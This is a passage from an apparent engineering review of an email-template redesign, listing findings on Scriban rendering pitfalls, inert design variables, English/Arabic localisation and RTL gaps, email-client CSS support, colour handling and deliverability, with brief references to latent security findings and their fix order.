**F3 — WP-P arms three latent findings.** The attachment read primitive (P2-A) and the bulk-send fan-out (P1-D) are not exploitable today *precisely because* the deferred pipeline never processes tenant rows. Fixing the pipeline in isolation converts both to live. Ship WP-P, WP-B and WP-F together.

**F4 — `DesignVariables` is inert.** Persisted at `MessageTemplate.cs:78`, returned by queries, JSON-validated, cloned — but **neither `TemplateRenderer` nor `SmtpEmailSender` reads it.** Changing those hexes changes the admin editor's design panel and nothing else. Pixels come from `ScripeEmailTheme` constants baked into `Body` at seed time. Do not let a reviewer accept a `DesignVariables` recolor as evidence the redesign shipped. Related: `backgroundColor:"#05050C"` currently advertises a dark background the default light render does not use — under D1 that inconsistency resolves.

**F5 — Scriban is a full template engine, not string replacement.** `TemplateRenderer.cs:97-123`. Any literal `{{` introduced by a redesign — a CSS sequence, or `}}` formed by adjacent closing braces after minification — is parsed as code and **breaks all 20 templates at once**. Today's CSS is safe only because every `}` closer is newline-separated. The WP-T minifier makes this a live hazard: test render all 20 templates after minification.

**F6 — Undefined Scriban variables render as empty string.** `{{FooterText}}` is threaded into every seeded body (`:133,136`) and a repo-wide grep finds it **only** in the seeder — no sender supplies it. The footer's first `<p>` (`ScripeEmailTheme.cs:356`) is blank on every send today. Separately, the copyright year is *baked* at `:148` (`DateTime.UtcNow.Year`), not tokenized — it self-corrects on the first boot after Jan 1, which also bumps `Version` on all 20 rows and looks like an unexplained change.

**F7 — EN/AR drift that survives a recolor.** `PlaceholderSchema` is shared verbatim between languages (`:385-404`), so the Arabic editor previews English samples (`"Ahmed Hassan"`, `"February"`, `"$299.00"`). Pluralization exists in EN and is dropped in AR (`{{ExpiryHours}} hour(s)` → `ساعة` singular-only; `day(s)` → `أيام` plural-only). `text-transform:uppercase` is a no-op for Arabic, so AR metric tiles and card headings read visually lighter than EN — removing uppercase per §20 fixes this as a side effect. `Badge`, `LinkFallback` and `Steps` are used by **no** seeded template, so their RTL and tone paths are untested by the seeder.

**F8 — RTL is one manually-threaded bool across 16 files.** Any new call site that forgets `rtl: true` silently ships LTR Arabic — and five of the five inline producers already do exactly that. A culture-derived parameter would be more robust, but that is the **one** change that ripples into all 16 consumers and breaks D4's zero-consumer-edit property. Keep the bool for WP-T; consider the signature change as a separate, later package.

**F9 — Client breakage that will not show in a browser preview.** Outlook Windows ignores `border-radius`, `box-shadow`, `letter-spacing`, `text-transform`, `max-width`, `@media`, `padding` on `inline-block`, and percentage `<td width>` + padding. Gmail strips `<html>`/`<head>`, rewrites `<body>` to a `<div>`, namespaces classes, and supports no `prefers-color-scheme` on any platform. The Gmail app with a **non-Google** account (GANGA) strips `<style>` entirely. Yahoo/AOL strip `@media` in some contexts. **Verify in Litmus or Email on Acid, never in a browser** — and note the frontend previews cannot show the shipped design at all today (light-only, LTR-only, design-blind).

**F10 — Wide-gamut and print.** `#C6FF00` sits near the sRGB edge; Apple Mail is color-managed while Gmail Android and Outlook Windows are not, so on P3 displays with untagged sRGB the lime shifts acid. Never ship an untagged asset containing lime. Large saturated color blocks also correlate with Gmail's Promotions-tab classification — for transactional mail, the area budget in D.7 is a deliverability lever, not just taste. And most clients print with backgrounds off, which is why D1-EXCEPTION exists: a dark invoice prints blank.

**F11 — Two claims in the source material are wrong and were corrected here.** (a) `#A8D900` "LimeDim" — rejected; DESIGN.md defines one Signal Lime and §20 bans off-palette brand hex. (b) "filename entropy protects `/api/files`" — false for `profile-image`, where filenames are the admin's username (`ImageService.cs:128`). Do not re-derive either from the raw audits.

**F12 — Deliverability is not a security finding but will bite.** All nine role aliases (`appsettings.json:466-490`) send through one authenticated relay account. Verify SPF/DKIM cover every alias domain before enabling more, and confirm the `Return-Path`/`Message-ID` changes in WP-X against your MTA — a duplicate `Message-ID` is a rejection trigger on some receivers.